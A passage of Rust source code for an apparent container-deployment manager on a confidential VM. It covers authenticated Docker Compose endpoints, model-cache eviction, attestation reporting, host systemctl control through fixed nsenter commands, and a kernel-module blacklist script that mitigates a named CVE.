    let temp_env_file_for_retry = temp_env_file.clone();

    // MATERIALIZE-only: run the prologue (already done above: lock, validate_tag
    // age-guard, fetch+write compose, env validation, temp-env-file, project
    // resolve), then run ONLY the `pull` + `build` phases — STOP before `up`.
    // The old model keeps serving; nothing is activated. We record a DISTINCT
    // lower-privilege `compose_stage` action (NOT compose_up) and DO NOT write
    // deployed_* or persist deployed.json (staging activates nothing, so a
    // compose_up record / deployed flip would make /version + the attested log
    // LIE about what is running). The success hook only rotates on `compose_up`,
    // so the attached completion notice reports the stage outcome to Slack
    // without touching deployed state. A terminal `staged` event marks
    // materialization done and lists the landed image digests. Weight download
    // is the compose file's EXISTING model-downloader service, selected via the
    // `services` field with platform-controlled HF_HUB_OFFLINE in `env`.
    if payload.materialize_only {
        let mut stream = match stream_docker_compose_phased(
            &state.work_dir,
            &project,
            &[&["pull", "--ignore-buildable"], &["build"]], // STOP before `up`
            &file,
            &state.env_files,
            &payload.services,
            temp_env_file,
            false,
        ) {
            Ok(s) => s,
            Err(e) => return err_response(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
        };
        stream.compose_guard = Some(guard);
        stream.staged = Some(StagedMeta {
            work_dir: state.work_dir.clone(),
            project: project.clone(),
            file: file.clone(),
            env_files: state.env_files.clone(),
            services: payload.services.clone(),
            temp_env_file: temp_env_file_for_retry,
            tag: payload.tag.clone(),
            file_sha256: file_sha256.clone(),
        });

        let actor = extract_actor(&headers);
        let action = DeploymentAction {
            timestamp: timestamp_now(),
            action: "compose_stage".into(),
            image: None,
            tag: Some(payload.tag.clone()),
            commit: Some(tag_info.commit_sha.clone()),
            file: Some(file.clone()),
            file_sha256: Some(file_sha256.clone()),
            services: payload.services.clone(),
            container: None,
        };
        if record_action(&state, &action).await.is_err() {
            return err_response(StatusCode::INTERNAL_SERVER_ERROR, "Failed to persist action log");
        }
        // Slack outcome only — never touches deployed state (rotation is gated
        // on compose_up).
        stream.completion = Some(notify::CompletionNotice {
            state: state.clone(),
            action,
            actor,
            project: project.clone(),
        });

        return Response::builder()
            .status(StatusCode::OK)
            .header("Content-Type", "application/x-ndjson")
            .body(Body::from_stream(stream))
            .unwrap();
    }

    let mut stream = match stream_docker_compose_phased(
        &state.work_dir,
        &project,
        &[&["pull", "--ignore-buildable"], &["build"], &up_args],
        &file,
        &state.env_files,
        &payload.services,
        temp_env_file,
        false,
    ) {
        Ok(s) => s,
        Err(e) => return err_response(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
    };
    stream.compose_guard = Some(guard);
    stream.endpoint_retry = Some(EndpointRetry {
        work_dir: state.work_dir.clone(),
        project: project.clone(),
        up_args: up_args.iter().map(|s| s.to_string()).collect(),
        file: file.clone(),
        env_files: state.env_files.clone(),
        services: payload.services.clone(),
        temp_env_file: temp_env_file_for_retry,
    });

    let actor = extract_actor(&headers);
    let action = DeploymentAction {
        timestamp: timestamp_now(),
        action: "compose_up".into(),
        image: None,
        tag: Some(payload.tag.clone()),
        commit: Some(tag_info.commit_sha.clone()),
        file: Some(file.clone()),
        file_sha256: Some(file_sha256.clone()),
        services: payload.services,
        container: None,
    };
    if record_action(&state, &action).await.is_err() {
        return err_response(StatusCode::INTERNAL_SERVER_ERROR, "Failed to persist action log");
    }
    // Defer the Slack notification to stream completion so it reports the real
    // deploy outcome (succeeded/failed) rather than just "started".
    stream.completion = Some(notify::CompletionNotice {
        state: state.clone(),
        action,
        actor,
        project: project.clone(),
    });

    // Eager in-memory write of the legacy top-level fields = last-ATTEMPTED up
    // (byte-identical to pre-#46 behavior; /version surfaces these). The new
    // per-project `deployed_projects` map is updated only on SUCCESS in the
    // stream-completion hook above, so it always reflects last-SUCCEEDED and a
    // failed attempt never appears as a project's `current`.
    *state.deployed_tag.write().expect("deployed_tag lock poisoned") = Some(payload.tag);
    *state.deployed_commit.write().expect("deployed_commit lock poisoned") = Some(tag_info.commit_sha);
    *state.deployed_file.write().expect("deployed_file lock poisoned") = Some(file);
    *state.deployed_file_sha256.write().expect("deployed_file_sha256 lock poisoned") = Some(file_sha256);

    Response::builder()
        .status(StatusCode::OK)
        .header("Content-Type", "application/x-ndjson")
        .body(Body::from_stream(stream))
        .unwrap()
}

async fn compose_down(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(payload): Json<ComposeDownRequest>,
) -> Response {
    if let Err((code, msg)) = verify_bearer_token_raw(&headers, &state.bearer_tokens) {
        return err_response(code, msg);
    }

    let file = payload.file.unwrap_or_else(|| "docker-compose.yml".into());
    if let Err((code, msg)) = validate_request_paths(Some(&payload.tag), Some(&file)) {
        return err_response(code, msg);
    }
    if let Err((code, msg)) = validate_service_names(&payload.services) {
        return err_response(code, msg);
    }

    let guard = match state.try_acquire_compose_lock(
        "compose_down",
        Some(payload.tag.clone()),
        Some(file.clone()),
        payload.services.clone(),
        None,
    ).await {
        Ok(g) => g,
        Err(_) => {
            return err_response(StatusCode::CONFLICT, state.conflict_message().await);
        }
    };

    let tag_info = match validate_tag(&state, &payload.tag).await {
        Ok(info) => info,
        Err((code, msg)) => return err_response(code, msg),
    };

    if !payload.env.is_empty() {
        if let Err(msg) = validate_env_vars(&payload.env) {
            return err_response(StatusCode::BAD_REQUEST, msg);
        }
    }

    // Resolve the Compose project: default when omitted, else a validated
    // override (see resolve_compose_project / compose_up).
    let project = match resolve_compose_project(payload.project.as_deref(), &state.work_dir) {
        Ok(p) => p,
        Err(msg) => return err_response(StatusCode::BAD_REQUEST, msg),
    };

    let mut args = vec!["down"];
    if payload.volumes {
        args.push("-v");
    }

    let temp_env_file = if !payload.env.is_empty() {
        match write_temp_env_file(&state.work_dir, &payload.env) {
            Ok(p) => Some(p),
            Err(e) => return err_response(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
        }
    } else {
        None
    };

    let mut stream = match stream_docker_compose(
        &state.work_dir,
        &project,
        &args,
        &file,
        &state.env_files,
        &payload.services,
        temp_env_file,
    ) {
        Ok(s) => s,
        Err(e) => return err_response(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
    };
    stream.compose_guard = Some(guard);

    let actor = extract_actor(&headers);
    let action = DeploymentAction {
        timestamp: timestamp_now(),
        action: "compose_down".into(),
        image: None,
        tag: Some(payload.tag),
        commit: Some(tag_info.commit_sha),
        file: Some(file),
        file_sha256: None,
        services: payload.services,
        container: None,
    };
    if record_action(&state, &action).await.is_err() {
        return err_response(StatusCode::INTERNAL_SERVER_ERROR, "Failed to persist action log");
    }
    // compose_down LIFECYCLE: deployed state is deliberately LEFT INTACT on a
    // down. The success hook only rotates on `compose_up`, so /version keeps
    // reporting the last-deployed tuple after a teardown. Teardown is observed
    // via /docker/ps (which reflects the actually-running containers), not by
    // clearing deployed state here. This matches pre-#46 behavior (down never
    // cleared the deployed_* fields) and is made explicit so the reconciler
    // does not treat a stale `current` as "still running".
    stream.completion = Some(notify::CompletionNotice {
        state: state.clone(),
        action,
        actor,
        project,
    });

    Response::builder()
        .status(StatusCode::OK)
        .header("Content-Type", "application/x-ndjson")
        .body(Body::from_stream(stream))
        .unwrap()
}

async fn compose_logs(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    body: Option<Json<LogsRequest>>,
) -> impl IntoResponse {
    if let Err(e) = verify_bearer_token(&headers, &state.bearer_tokens) {
        return e;
    }

    let (file, project, tail, services) = body
        .map(|b| (b.file.clone(), b.project.clone(), b.tail, b.services.clone()))
        .unwrap_or((None, None, default_tail(), vec![]));

    let project = match resolve_compose_project(project.as_deref(), &state.work_dir) {
        Ok(project) => project,
        Err(message) => return err(StatusCode::BAD_REQUEST, message),
    };

    let file = file.unwrap_or_else(|| "docker-compose.yml".into());
    if let Err((code, msg)) = validate_request_paths(None, Some(&file)) {
        return err(code, msg);
    }
    if let Err((code, msg)) = validate_service_names(&services) {
        return err(code, msg);
    }
    let tail_str = tail.to_string();

    match run_docker_compose(&state.work_dir, &["logs", "--tail", &tail_str], &file, &state.env_files, &services, &project) {
        Ok(output) => ok_output(output),
        Err(e) => err(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
    }
}

async fn docker_ps(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> impl IntoResponse {
    if let Err(e) = verify_bearer_token(&headers, &state.bearer_tokens) {
        return e;
    }

    match run_command("docker", &["ps", "--format", "json"]) {
        Ok(output) => ok_output(output),
        Err(e) => err(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
    }
}

async fn status(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Response {
    if let Err((code, msg)) = verify_bearer_token_raw(&headers, &state.bearer_tokens) {
        return err_response(code, msg);
    }

    let in_flight = state.in_flight.lock().ok().and_then(|guard| guard.clone());
    Response::builder()
        .status(StatusCode::OK)
        .header("Content-Type", "application/json")
        .body(Body::from(
            serde_json::to_string(&OperationStatusResponse {
                status: "ok".into(),
                in_flight,
            })
            .unwrap(),
        ))
        .unwrap()
}

async fn docker_restart(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(payload): Json<RestartRequest>,
) -> impl IntoResponse {
    if let Err(e) = verify_bearer_token(&headers, &state.bearer_tokens) {
        return e;
    }

    if let Err(m) = validate_service_name(&payload.container) {
        return err(StatusCode::BAD_REQUEST, m.replace("service", "container"));
    }

    let _guard = match state.try_acquire_compose_lock(
        "docker_restart",
        None,
        None,
        vec![],
        Some(payload.container.clone()),
    ).await {
        Ok(g) => g,
        Err(_) => {
            return err(StatusCode::CONFLICT, state.conflict_message().await);
        }
    };

    info!(command = "docker restart", container = %payload.container, "Running command");

    match run_command("docker", &["restart", &payload.container]) {
        Ok(_) => {
            let actor = extract_actor(&headers);
            let action = DeploymentAction {
                timestamp: timestamp_now(),
                action: "docker_restart".into(),
                image: None,
                tag: None,
                commit: None,
                file: None,
                file_sha256: None,
                services: vec![],
                container: Some(payload.container),
            };
            if record_action(&state, &action).await.is_err() {
                return err(StatusCode::INTERNAL_SERVER_ERROR, "Failed to persist action log");
            }
            notify::spawn_action(&state, &action, &actor, Some(true));
            ok(None)
        }
        Err(e) => {
            error!(command = "docker restart", container = %payload.container, error = %e, "Command failed");
            err(StatusCode::INTERNAL_SERVER_ERROR, e.to_string())
        }
    }
}

async fn docker_clean(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(payload): Json<CleanRequest>,
) -> impl IntoResponse {
    if let Err(e) = verify_bearer_token(&headers, &state.bearer_tokens) {
        return e;
    }

    if !payload.volumes && !payload.images && !payload.containers {
        return err(StatusCode::BAD_REQUEST, "At least one of 'volumes', 'images', or 'containers' must be true");
    }

    let _guard = match state.try_acquire_compose_lock("docker_clean", None, None, vec![], None).await {
        Ok(g) => g,
        Err(_) => {
            return err(StatusCode::CONFLICT, state.conflict_message().await);
        }
    };

    match run_docker_prune(payload.volumes, payload.images, payload.containers) {
        Ok(_) => {
            let actor = extract_actor(&headers);
            let action = DeploymentAction {
                timestamp: timestamp_now(),
                action: "docker_clean".into(),
                image: None,
                tag: None,
                commit: None,
                file: None,
                file_sha256: None,
                services: vec![],
                container: None,
            };
            if record_action(&state, &action).await.is_err() {
                return err(StatusCode::INTERNAL_SERVER_ERROR, "Failed to persist action log");
            }
            notify::spawn_action(&state, &action, &actor, Some(true));
            ok(None)
        }
        Err(e) => err(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
    }
}

/// Selectively evict ONE model's weights/cache from the shared HuggingFace
/// cache volume, leaving every other model's warm cache intact. This is the
/// targeted alternative to `/docker/clean`'s blind `docker volume prune -f`.
///
/// Safety guard: refuses with 409 if a RUNNING container is actively serving
/// the SAME model (matched on `--model-path`/`--model` arg or a `MODEL_NAME`-
/// style env). Evicting a DIFFERENT model's weights while others run is safe
/// and is the whole point of being selective.
async fn docker_evict(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(payload): Json<EvictRequest>,
) -> impl IntoResponse {
    if let Err(e) = verify_bearer_token(&headers, &state.bearer_tokens) {
        return e;
    }

    let model = payload.model.trim().to_string();
    let hub_dir = match model_to_hub_dir(&model) {
        Ok(d) => d,
        Err(msg) => return err(StatusCode::BAD_REQUEST, msg),
    };

    // Serialize against compose up/down etc. so we never race a deploy that is
    // (re)downloading the very weights we're about to delete.
    let _guard = match state
        .try_acquire_compose_lock("docker_evict", None, None, vec![], Some(model.clone()))
        .await
    {
        Ok(g) => g,
        Err(_) => return err(StatusCode::CONFLICT, state.conflict_message().await),
    };

    // Resolve the cache volume: explicit override, else autodetect across the
    // typo / project-prefix variants from what actually exists on the host.
    let volume = match payload.cache_volume.as_deref().map(str::trim) {
        Some(v) if !v.is_empty() => {
            // A named volume only — never a host path (would bind-mount the host
            // into the rm container). Then confirm it actually exists.
            if let Err(msg) = validate_volume_name(v) {
                return err(StatusCode::BAD_REQUEST, msg);
            }
            let volumes = match list_docker_volumes().await {
                Ok(v) => v,
                Err(e) => return err(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
            };
            if !volumes.iter().any(|existing| existing == v) {
                return err(
                    StatusCode::NOT_FOUND,
                    format!("cache_volume '{v}' is not an existing Docker named volume on this host"),
                );
            }
            v.to_string()
        }
        _ => {
            let volumes = match list_docker_volumes().await {
                Ok(v) => v,
                Err(e) => return err(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
            };
            match resolve_hf_cache_volume(&volumes) {
                Ok(v) => v,
                Err(msg) => return err(StatusCode::NOT_FOUND, msg),
            }
        }
    };

    // Safety guard: refuse to evict weights for a model that is actively served.
    // (Only relevant when weights are in scope; a pure "cache" evict is harmless.)
    if matches!(payload.target, EvictTarget::Weights | EvictTarget::Both) {
        match containers_serving_model(&model).await {
            Ok(running) if !running.is_empty() => {
                return err(
                    StatusCode::CONFLICT,
                    format!(
                        "refusing to evict weights for '{}': actively served by running container(s): {}",
                        model,
                        running.join(", ")
                    ),
                );
            }
            Ok(_) => {}
            Err(e) => {
                // Fail closed: if we can't determine what's running, don't delete.
                return err(
                    StatusCode::INTERNAL_SERVER_ERROR,
                    format!("could not determine running containers: {e}"),
                );
            }
        }
    }

    info!(
        command = "docker_evict",
        model = %model,
        hub_dir = %hub_dir,
        volume = %volume,
        target = ?payload.target,
        "Evicting model from cache volume"
    );

    let mut removed_paths: Vec<String> = Vec::new();
    let mut freed_bytes: u64 = 0;
    // Best-effort cache failures are collected, not fatal — see below.
    let mut cache_errors: Vec<String> = Vec::new();

    // Weights subtree: hub/models--org--repo. A removal *failure* here is fatal
    // (500); a simply-absent dir is not an error (reported as "nothing to evict").
    if matches!(payload.target, EvictTarget::Weights | EvictTarget::Both) {
        let rel = format!("hub/{hub_dir}");
        match evict_subtree(&volume, &rel).await {
            Ok(outcome) => {
                if outcome.existed {
                    freed_bytes += outcome.freed_bytes;
                    removed_paths.push(format!("{volume}:/{rel}"));
                }
            }
            Err(e) => return err(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
        }
    }

    // Compile/kernel caches: best-effort only — these are hash-keyed and not
    // cleanly attributable to one model, so we only clear model-named subdirs
    // if they happen to exist. A failure here must NOT 500 (and especially must
    // not discard an already-completed weights removal): collect and report it.
    if matches!(payload.target, EvictTarget::Cache | EvictTarget::Both) {
        for rel in model_cache_rels(&hub_dir) {
            match evict_subtree(&volume, &rel).await {
                Ok(outcome) => {
                    if outcome.existed {
                        freed_bytes += outcome.freed_bytes;
                        removed_paths.push(format!("{volume}:/{rel}"));
                    }
                }
                Err(e) => cache_errors.push(format!("{rel}: {e}")),
            }
        }
    }

    let action = DeploymentAction {
        timestamp: timestamp_now(),
        action: "docker_evict".into(),
        image: None,
        tag: None,
        commit: None,
        file: None,
        file_sha256: None,
        services: vec![],
        container: Some(model.clone()),
    };
    if record_action(&state, &action).await.is_err() {
        return err(StatusCode::INTERNAL_SERVER_ERROR, "Failed to persist action log");
    }
    let actor = extract_actor(&headers);
    notify::spawn_action(&state, &action, &actor, Some(true));

    let cache_note = if matches!(payload.target, EvictTarget::Cache | EvictTarget::Both) {
        " (compile/kernel caches are hash-keyed and best-effort; only model-named subdirs, if any, were cleared)"
    } else {
        ""
    };
    let mut summary = if removed_paths.is_empty() {
        format!("nothing to evict for '{model}' in volume '{volume}' (not present){cache_note}")
    } else {
        format!(
            "evicted '{}' from volume '{}': removed {} ({}){}",
            model,
            volume,
            removed_paths.join(", "),
            format_bytes(freed_bytes),
            cache_note
        )
    };
    // Best-effort cache failures never fail the request (weights may already be
    // gone) — surface them in the success message so the caller can see them.
    if !cache_errors.is_empty() {
        summary.push_str(&format!(
            "; best-effort cache cleanup had errors: {}",
            cache_errors.join("; ")
        ));
    }
    ok_output(summary)
}

/// Human-readable byte count for the eviction summary (best-effort).
fn format_bytes(bytes: u64) -> String {
    const UNITS: &[&str] = &["B", "KiB", "MiB", "GiB", "TiB"];
    if bytes == 0 {
        return "0 B".into();
    }
    let mut v = bytes as f64;
    let mut u = 0;
    while v >= 1024.0 && u < UNITS.len() - 1 {
        v /= 1024.0;
        u += 1;
    }
    if u == 0 {
        format!("{bytes} B")
    } else {
        format!("{v:.2} {} ({bytes} bytes)", UNITS[u])
    }
}

// --- Attestation ---

#[derive(Deserialize)]
struct AttestationQuery {
    nonce: Option<String>,
}

#[derive(Serialize)]
struct AttestationResponse {
    actions: Vec<DeploymentAction>,
    actions_hash: String,
    nonce: String,
    nonce_source: String,
    quote: String,
    event_log: String,
    report_data: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    vm_config: String,
}

fn parse_nonce(nonce: Option<&str>) -> Result<([u8; 32], &'static str), (StatusCode, String)> {
    match nonce {
        Some(hex_str) => {
            let bytes = hex::decode(hex_str).map_err(|_| {
                (StatusCode::BAD_REQUEST, "nonce must be hex-encoded".into())
            })?;
            if bytes.len() != 32 {
                return Err((
                    StatusCode::BAD_REQUEST,
                    "nonce must be exactly 32 bytes (64 hex chars)".into(),
                ));
            }
            let mut arr = [0u8; 32];
            arr.copy_from_slice(&bytes);
            Ok((arr, "client"))
        }
        None => {
            use rand::RngCore;
            let mut arr = [0u8; 32];
            rand::thread_rng().fill_bytes(&mut arr);
            Ok((arr, "server"))
        }
    }
}

async fn attestation_report(
    State(state): State<Arc<AppState>>,
    Query(query): Query<AttestationQuery>,
) -> Response {
    let (nonce_bytes, nonce_source) = match parse_nonce(query.nonce.as_deref()) {
        Ok(v) => v,
        Err((code, msg)) => return err_response(code, msg),
    };
    let nonce_hex = hex::encode(nonce_bytes);

    let deployed = deployed_snapshot(&state);
    let actions = {
        let guard = state.actions.read().await;
        report_actions(&guard, Timestamp::now(), &deployed)
    };

    let (actions_hash_hex, report_data) = attestation_binding(&actions, &nonce_bytes);

    let client = dstack::DstackClient::new();
    let quote_response = match client.get_quote(report_data).await {
        Ok(r) => r,
        Err(e) => {
            return err_response(
                StatusCode::SERVICE_UNAVAILABLE,
                format!("dstack unavailable: {e}"),
            )
        }
    };

    let resp = AttestationResponse {
        actions,
        actions_hash: actions_hash_hex,
        nonce: nonce_hex,
        nonce_source: nonce_source.into(),
        quote: quote_response.quote,
        event_log: quote_response.event_log,
        report_data: quote_response.report_data,
        vm_config: quote_response.vm_config,
    };

    Response::builder()
        .status(StatusCode::OK)
        .header("Content-Type", "application/json")
        .body(Body::from(serde_json::to_string(&resp).unwrap()))
        .unwrap()
}

async fn version(State(state): State<Arc<AppState>>) -> impl IntoResponse {
    // Top-level tag/commit/file/file_sha256 stay byte-identical to the
    // pre-#46 single-tuple contract: they mirror the LAST-written project's
    // `current`. The additive `projects` map exposes per-project
    // {current, previous} for the external reconciler; it is omitted entirely
    // when empty, so single-project CVMs see no shape change.
    let tag = state.deployed_tag.read().expect("deployed_tag lock poisoned").clone();
    let commit = state.deployed_commit.read().expect("deployed_commit lock poisoned").clone();
    let file = state.deployed_file.read().expect("deployed_file lock poisoned").clone();
    let file_sha256 = state.deployed_file_sha256.read().expect("deployed_file_sha256 lock poisoned").clone();
    let projects = state.deployed_projects.read().expect("deployed_projects lock poisoned").clone();
    (StatusCode::OK, Json(StatusResponse { status: "ok".into(), tag, commit, file, file_sha256, output: None, exit_code: None, error: None, image: state.running_image.clone(), projects }))
}

// --- Dstack guest-agent management ---

// SECURITY: this MUST stay a compile-time constant. The handler runs nsenter into
// PID 1's namespaces with CAP_SYS_ADMIN; an attacker-controlled unit name would
// give them arbitrary host-side systemctl, i.e. RCE on the CVM host.
const DSTACK_AGENT_UNIT: &str = "dstack-guest-agent.service";

const DSTACK_AGENT_ACTIONS: &[&str] = &["start", "stop", "restart", "status"];

// systemctl restart on a stuck unit can sit in `deactivating` for the full
// TimeoutStopSec (commonly 90s). Cap the wait so we never hold a request thread
// indefinitely.
const SYSTEMCTL_TIMEOUT: Duration = Duration::from_secs(120);

// --- algif_aead kernel blacklist (CVE-2026-31431) ---

// SECURITY: this MUST stay a compile-time constant. The script runs via
// `nsenter -- sh -c <script>` into PID 1's namespaces with CAP_SYS_ADMIN.
// An attacker-controlled fragment would give them arbitrary RCE on the CVM
// host.
//
// Writes `/run/modprobe.d/disable-algif-aead.conf` (tmpfs — wiped on reboot,
// so this is reapplied at every compose-manager startup) and unloads the
// modules if currently loaded. The dstack-OS rootfs is dm-verity readonly, so
// `/etc/modprobe.d/` cannot be used; `/run/modprobe.d/` is also read by kmod.
//
// kmod install-rules key on the RESOLVED MODULE NAME, not on transitive
// deps — so a rule for the `algif` parent does NOT block loads of children
// like `algif_hash`. We need one install-rule per module name (verified
// live on gpu03: with only `algif`+`algif_aead` rules in place, `modprobe
// algif_hash` still loaded the module). The unload loop covers already-
// resident modules; the install-rules block future (auto)loads.
//
// `set -e` makes the write half fail loud (otherwise a printf failure would
// silently leave the blacklist file missing while the script still exited 0).
// modprobe -r is `|| true` because the module legitimately may not be loaded.
// The final lsmod check fails the script if any algif* module is still
// resident — that's the only signal the caller has that mitigation took.
//
// Mitigates CVE-2026-31431 ("Copy Fail") in the AF_ALG userspace crypto API.
const ALGIF_BLACKLIST_SCRIPT: &str = "\
set -e; \
mkdir -p /run/modprobe.d; \
printf 'install algif_aead /bin/true\\ninstall algif_hash /bin/true\\ninstall algif_skcipher /bin/true\\ninstall algif_rng /bin/true\\ninstall algif /bin/true\\n' > /run/modprobe.d/disable-algif-aead.conf; \
for m in algif_aead algif_hash algif_skcipher algif_rng algif; do \
    modprobe -r \"$m\" 2>/dev/null || true; \
done; \
if lsmod | awk '{print $1}' | grep -q '^algif'; then \
    echo 'algif module still resident after unload' >&2; \
    exit 1; \
fi";

const ALGIF_BLACKLIST_TIMEOUT: Duration = Duration::from_secs(15);

struct AlgifBlacklistOutput {
    stdout: String,
    stderr: String,
    success: bool,
}

impl AlgifBlacklistOutput {
    fn combined(&self) -> String {
        match (self.stdout.is_empty(), self.stderr.is_empty()) {
            (true, true) => String::new(),
            (false, true) => self.stdout.clone(),
            (true, false) => self.stderr.clone(),
            (false, false) => format!("{}\n{}", self.stdout, self.stderr),
        }
    }
}

// Runs ALGIF_BLACKLIST_SCRIPT against the CVM host's PID 1 namespaces via
// nsenter. Requires the container to be started with `pid: host` and
// CAP_SYS_ADMIN (already required by the existing host-systemctl path).
async fn apply_algif_blacklist_on_host() -> Result<AlgifBlacklistOutput> {
    info!(
        command = "nsenter ... sh -c <algif blacklist>",
        timeout_secs = ALGIF_BLACKLIST_TIMEOUT.as_secs(),
        "Applying algif_aead kernel blacklist on host"
    );

    let invocation = AsyncCommand::new("nsenter")
        .args([
            "-t", "1", "-m", "-u", "-i", "-n", "-p", "--",
            "sh", "-c", ALGIF_BLACKLIST_SCRIPT,
        ])
        .output();

    let output = match tokio::time::timeout(ALGIF_BLACKLIST_TIMEOUT, invocation).await {
        Ok(Ok(o)) => o,
        Ok(Err(e)) => {
            return Err(anyhow!(e).context("Failed to execute: nsenter -- sh -c <algif blacklist>"));
        }
        Err(_) => {
            return Err(anyhow!(
                "nsenter -- sh -c <algif blacklist> timed out after {}s",
                ALGIF_BLACKLIST_TIMEOUT.as_secs()
            ));
        }
    };

    Ok(AlgifBlacklistOutput {
        stdout: String::from_utf8_lossy(&output.stdout).to_string(),
        stderr: String::from_utf8_lossy(&output.stderr).to_string(),
        success: output.status.success(),
    })
}

async fn algif_blacklist_action(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> impl IntoResponse {
    if let Err(e) = verify_bearer_token(&headers, &state.bearer_tokens) {
        return e;
    }

    let result = apply_algif_blacklist_on_host().await;

    // Log the attempt regardless of outcome — a failed re-apply is valuable
    // forensic signal, matching the dstack-agent action-logging pattern.
    let succeeded = matches!(&result, Ok(r) if r.success);
    let action_name = match &result {
        Ok(r) if r.success => "kernel_algif_blacklist_ok",
        Ok(_) => "kernel_algif_blacklist_script_failed",
        Err(_) => "kernel_algif_blacklist_invocation_failed",
    };
    let actor = extract_actor(&headers);
    let action = DeploymentAction {
        timestamp: timestamp_now(),
        action: action_name.into(),
        image: None,
        tag: None,
        commit: None,
        file: None,
        file_sha256: None,
        services: vec![],
        container: None,
    };
    // Persist failures are logged inside record_action; the original code did
    // not abort the request on a persist error here, so neither do we.
    let _ = record_action(&state, &action).await;
    notify::spawn_action(&state, &action, &actor, Some(succeeded));

    let result = match result {
        Ok(r) => r,
        Err(e) => {
            error!(error = %e, "Failed to apply algif blacklist on host");
            return err(StatusCode::INTERNAL_SERVER_ERROR, e.to_string());
        }
    };

    if !result.success {
        error!(
            stdout = %result.stdout,
            stderr = %result.stderr,
            "algif blacklist script reported non-zero exit"
        );
        return err(
            StatusCode::INTERNAL_SERVER_ERROR,
            format!("algif blacklist script failed: {}", result.combined()),
        );
    }

    ok_output(result.combined())
}

fn is_valid_dstack_action(action: &str) -> bool {
    DSTACK_AGENT_ACTIONS.contains(&action)
}

struct SystemctlOutput {
    stdout: String,
    stderr: String,
    exit_code: Option<i32>,
    success: bool,
}

impl SystemctlOutput {
    fn combined(&self) -> String {
        match (self.stdout.is_empty(), self.stderr.is_empty()) {
            (true, true) => String::new(),
            (false, true) => self.stdout.clone(),
            (true, false) => self.stderr.clone(),
            (false, false) => format!("{}\n{}", self.stdout, self.stderr),
        }
    }
}

async fn dstack_agent_action(
    State(state): State<Arc<AppState>>,
    AxumPath(action): AxumPath<String>,
    headers: HeaderMap,
) -> impl IntoResponse {
    if let Err(e) = verify_bearer_token(&headers, &state.bearer_tokens) {
        return e;
    }

    if !is_valid_dstack_action(&action) {
        return err(
            StatusCode::BAD_REQUEST,
            format!(
                "invalid action '{}': must be one of {}",
                action,
                DSTACK_AGENT_ACTIONS.join(", ")
            ),
        );
    }

    info!(action = %action, unit = DSTACK_AGENT_UNIT, "Managing dstack-guest-agent");

    let result = match run_host_systemctl(&action, DSTACK_AGENT_UNIT).await {
        Ok(r) => r,
        Err(e) => {
            // Process-level failure: nsenter binary missing, missing CAP_SYS_ADMIN,
            // timeout, etc. This is infrastructure broken — always 500, never 200.
            error!(
                action = %action,
                unit = DSTACK_AGENT_UNIT,
                error = %e,
                "Failed to invoke systemctl on host"
            );
            return err(StatusCode::INTERNAL_SERVER_ERROR, e.to_string());
        }
    };

    let combined = result.combined();

    // For status, any process-level success is a useful response — exit 0 means
    // active, 3 means inactive, 4 means unit-not-found, etc. Surface the exit
    // code so clients can distinguish; don't hide an inactive unit behind a 500.
    if action == "status" {
        return ok_systemctl(combined, result.exit_code);
    }

    // start/stop/restart: log the attempt regardless of outcome (failed restarts
    // are valuable forensic signal), then map systemctl exit to HTTP status.
    let actor = extract_actor(&headers);
    let act = DeploymentAction {
        timestamp: timestamp_now(),
        action: format!("dstack_agent_{}", action),
        image: None,
        tag: None,
        commit: None,
        file: None,
        file_sha256: None,
        services: vec![],
        container: None,
    };
    if record_action(&state, &act).await.is_err() {
        return err(StatusCode::INTERNAL_SERVER_ERROR, "Failed to persist action log");
    }
    notify::spawn_action(&state, &act, &actor, Some(result.success));

    if !result.success {
        error!(
            action = %action,
            unit = DSTACK_AGENT_UNIT,
            exit_code = ?result.exit_code,
            "systemctl exited non-zero"
        );
        return err(
            StatusCode::INTERNAL_SERVER_ERROR,
            format!(
                "systemctl {} {} exited {}:\n{}",
                action,
                DSTACK_AGENT_UNIT,
                result
                    .exit_code
                    .map(|c| c.to_string())
                    .unwrap_or_else(|| "signal".into()),
                combined
            ),
        );
    }

    ok_systemctl(combined, result.exit_code)
}

// --- Host observability (read-only) ---
//
// Two GET endpoints that let the control plane build a GPU allocation map and
// decide what model weights / kernel caches to pre-stage. Both are strictly
// read-only: they shell out to `docker` (and best-effort `nvidia-smi`) but
// never mutate state, never touch a deploy, and never take the compose lock.
// They MUST NOT 500 just because an optional data source (nvidia-smi, a cache
// volume) is missing — optional fields are simply omitted instead.

#[derive(Serialize)]
struct GpuInfo {
    index: u32,
    #[serde(skip_serializing_if = "Option::is_none")]
    memory_total_mb: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    memory_used_mb: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    utilization_pct: Option<u32>,
    /// Container names that reserve this GPU (derived from docker, the
    /// authoritative source). Empty = the GPU is free / unclaimed.
    claimed_by: Vec<String>,
}

#[derive(Serialize)]
struct CacheVolume {
    name: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    size_bytes: Option<u64>,
}

#[derive(Serialize)]
struct HostCacheResponse {
    volumes: Vec<CacheVolume>,
    /// `models--org--repo` entries found under `hub/` in the HF cache volume(s).
    weights: Vec<String>,
}

/// Substrings that mark a docker volume as a model-weight / kernel cache. The
/// HuggingFace typo (`hugginface_cache`) genuinely exists in the fleet next to
/// the correct spelling, so both must match.
const CACHE_VOLUME_MARKERS: &[&str] = &[
    "huggingface_cache",
    "hugginface_cache",
    "vllm_cache",
    "compile_cache",
    "kernel_cache",
    "deep_gemm",
